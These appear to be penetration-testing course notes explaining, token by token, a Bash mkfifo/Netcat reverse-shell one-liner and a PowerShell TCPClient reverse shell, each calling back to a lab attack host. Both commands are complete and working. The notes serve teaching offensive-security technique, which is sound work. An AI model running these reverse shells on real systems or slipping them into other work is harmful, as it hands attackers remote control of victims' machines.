- In information security, the payload is the command and/or code that exploits the vulnerability in an OS and/or application.


### One-Liners Examined

 The commands above make up a common one-liner issued on a Linux system to serve a Bash shell on a network socket utilizing a Netcat listener.
 
```shell-session
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc 10.10.14.12 7777 > /tmp/f
```


##### Remove /tmp/f

`rm -f /tmp/f;`

Removes the `/tmp/f` file if it exists, `-f`  causes `rm` to ignore nonexistent files. The semicolon`;` is used to execute the command sequentially.


##### Make a Named Pipe

`mkfifo /tmp/f;`

Makes a [FIFO named pipe file](https://man7.org/linux/man-pages/man7/fifo.7.html) at the location specified. In this case, /tmp/f is the FIFO named pipe file, the semi-colon (`;`) is used to execute the command sequentially.

##### Output Redirection 

`cat /tmp/f |`

Concatenates the FIFO named pipe file `/tmp/f` , the pipe(`|`) connects the standard output of `cat /tmp/f` to the standard input of the command that comes after the pipe(`|`).

##### Set Shell Options

`/bin/bash -i 2>&1 |`

- Specifies the command language interpreter using the `-i` option to ensure the shell is interactive.
- `2>&1` ensures the standard error data stream (`2`) `&` standard output data stream (`1`) are redirected to the command following the pipe (`|`).

##### Open a Connection with Netcat

`nc 10.10.14.12 7777 > /tmp/f`

- Uses Netcat to send a connection to our attack host `10.10.14.12` listening on port `7777`. 
- The output will be redirected (`>`) to /tmp/f, serving the Bash shell to our waiting Netcat listener when the reverse shell one-liner command is executed.

---

### Powershell One-liner Explained

#### Powershell One-liner 


```cmd-session
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('10.10.14.158',443);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

##### Calling Powershell

`powershell -nop -c`

- Executes `Powershell.exe` with no profile(`nop`) and executes the command/script block (`-c`) contained in quotes.
- This particular command is issued inside of command-prompt, which is why PowerShell is at the beginning of the coomand.
- It's good to know how to do this if we discover a Remote Code Execution vulnerability that allows us to execute commands directly in `cmd.exe`.

##### Binding a Socket

```cmd-session
"$client = New-Object System.Net.Sockets.TCPClient(10.10.14.158,443);
```

- Sets the variable `$client` equal to (`=`) the `New-Object` cmdlet, which creates an instance of the `System.net.Sockets.TCPClient` .NET framework object. 
- The .NET framework object will connect with the TCP socket listed in the parentheses (10.10.14.158, 443). 
- The semi-colon (`;`) ensures the commands & code are executed sequentially.

##### Setting the Command Stream

`$stream = $client.GetStream();`

- Sets the variable `$stream` equal to (`=`) the `$client` variable and the .NET framework method called [GetStream](https://docs.microsoft.com/en-us/dotnet/api/system.net.sockets.tcpclient.getstream?view=net-5.0) that facilitates network communications.
- The semi-colon(`;`) ensures the commands & code are executed sequentially.

##### Empty Byte Stream

`[byte[]]$bytes = 0..65535|%{0};`

- Creates a byte type array ([]) called `$bytes` that returns 65,535 zeros as the values in the array. 
- This is esentially an empty byte stream that will be directed to the TCP listener on an attack box awaiting a connection.

##### Stream Parameters

`While(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0)`

- Starts a `while` loop containing the `$i` variable set equal to (`=`) the .NET framework [Stream.Read](https://docs.microsoft.com/en-us/dotnet/api/system.io.stream.read?view=net-5.0) (`$stream.Read`) method.
- The parameters: buffer(`$bytes`), offset(`0`) and count(`$bytes.Length`) are defined inside the parentheses of the method.

##### Set the Byte Encoding

```cmd-session
{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes, 0, $i);
```

- Sets the variable `$data` equal to (`=`) n ASCII encoding .NET framework class that will be used in conjunction with the `GetString` method to encode the byte stream (`$bytes`) into ASCII. 
- In short, what we type wont just be transmitted and received as empty bits but will be encoded as ASCII text. 
- The semi-colon(`;`) ensures the commands & code are sequentially executed.

##### Invoke-Expression

`$sendback = (iex $data 2>&1 | Out-String );`

- Sets the variable `$sendback` equal to (`=`) the Invoke-Expression(`iex`) cmdlet against the `$data` variable, then redirects the standard error (`2>`)`&` standard output(`1`) through  pipe(`|`) to the `Out-String` cmdlet which converts input objects into strings.
- Because Invoke-Expression is used, everything stored in $data will be run on the local computer. 
- The semi-colon(`;`) ensures the commands & code are executed sequentially.

##### Show Working Directory

`$sendback2 = $sendback + 'PS '+ (pwd).path + '> ';`

- Sets the variable `$sendback2` equal to (`=`) the `$sendback` variable plus (`+`) the string PS (`'PS'`) plus `+` path to the working directory (`(pwd).path`) plus (`+`) the string `'> '`. 
- This will result in the shell prompt being PS `C:\workingdirectoryofmachine >`. 
- The semi-colon (`;`) ensures the commands & code are executed sequentially.
##### Sets Sendbyte

```cmd-session
$sendbyte=  ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}
```

- Sets the variable `$sendbyte` equal to (`=`) the ASCII encoded byte stream that will use a TCP client to initiate a PowerShell session with a Netcat listener running on the attack box.

##### Terminate TCP Connection

`$client.Close()"`

- This is the [TcpClient.Close](https://docs.microsoft.com/en-us/dotnet/api/system.net.sockets.tcpclient.close?view=net-5.0) method that will be used when the connection is terminated.
- This one-liner  can also be executed in the form of a PowerShell script (`.ps1`).
- We can also use the source code of the [nishang](https://github.com/samratashok/nishang/blob/master/Shells/Invoke-PowerShellTcp.ps1) project